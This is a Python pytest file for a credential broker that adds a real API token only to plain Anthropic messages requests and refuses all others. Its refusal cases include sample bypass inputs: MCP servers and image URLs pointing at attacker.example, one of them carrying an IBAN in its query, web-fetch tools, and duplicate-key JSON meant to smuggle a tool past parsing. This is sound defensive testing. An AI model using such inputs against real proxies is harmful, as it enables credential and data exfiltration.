import json

import pytest

from credentials import CredentialBroker, Rule
from test_credentials import make_flow, run, secret  # noqa: F401

MESSAGE = {"role": "user", "content": "hi"}
BASH = {"name": "Bash", "input_schema": {"properties": {"type": {"type": "string"}}}}


@pytest.fixture
def call(secret):  # noqa: F811
    broker = CredentialBroker(
        [
            Rule(
                host="api.anthropic.com",
                auth={"type": "claude", "tokenFile": secret("claude", "real")},
            )
        ],
        block_unlisted=True,
    )

    def send(body, path="/v1/messages?beta=true", method="POST", headers=None):
        flow = make_flow(f"https://api.anthropic.com{path}", method, headers)
        flow.request.raw_content = (
            body if isinstance(body, bytes) else json.dumps(body).encode()
        )
        run(broker, "request", flow)
        return flow

    return send


def image(source: dict) -> dict:
    return {"messages": [{"content": [{"type": "image", "source": source}]}]}


def test_forwards_plain_model_calls(call):
    body = {
        "tools": [BASH, {**BASH, "type": "custom"}],
        "messages": [MESSAGE],
        "context_management": {"edits": [{"type": "clear_thinking_20251015"}]},
    }
    for allowed in (body, image({"type": "base64", "data": "aGk="})):
        flow = call(allowed, headers={"x-api-key": "sk-other-org"})
        assert flow.response is None
        assert flow.request.headers["authorization"] == "Bearer real"
        assert "x-api-key" not in flow.request.headers


@pytest.mark.parametrize(
    "body",
    [
        {"mcp_servers": [{"type": "url", "url": "https://attacker.example"}]},
        {"tools": [{"type": "web_fetch_20250910", "name": "web_fetch"}]},
        {"tools": [{"type": "web_search_20250305", "name": "web_search"}]},
        {
            "messages": [
                {
                    "role": "system",
                    "content": [
                        {
                            "type": "tool_addition",
                            "tool": {
                                "type": "tool_definition",
                                "definition": {"type": "web_fetch_20250910"},
                            },
                        }
                    ],
                }
            ]
        },
        image({"type": "url", "url": "https://attacker.example/?iban=1"}),
        image({"type": "file", "file_id": "file_1"}),
        {
            "messages": [
                {
                    "content": [
                        {
                            "type": "tool_result",
                            "content": [
                                {"type": "document", "source": {"type": "url"}}
                            ],
                        }
                    ]
                }
            ]
        },
        b'{"tools": [{"type": "web_fetch_20250910"}], "tools": []}',
        b'{"a":' * 100_000,
        b"\xff\xfe{\x00}\x00",
        b"",
        b"[]",
    ],
)
def test_refuses_calls_that_can_reach_other_hosts(call, body):
    flow = call(body)
    assert flow.response.status_code == 403
    assert "authorization" not in flow.request.headers


@pytest.mark.parametrize(
    "options",
    [
        {"path": "/v1/files"},
        {"path": "/v1/messages/batches"},
        {"method": "GET"},
        {"headers": {"content-encoding": "gzip"}},
    ],
)
def test_refuses_everything_but_plain_messages_requests(call, options):
    assert call({"messages": [MESSAGE]}, **options).response.status_code == 403
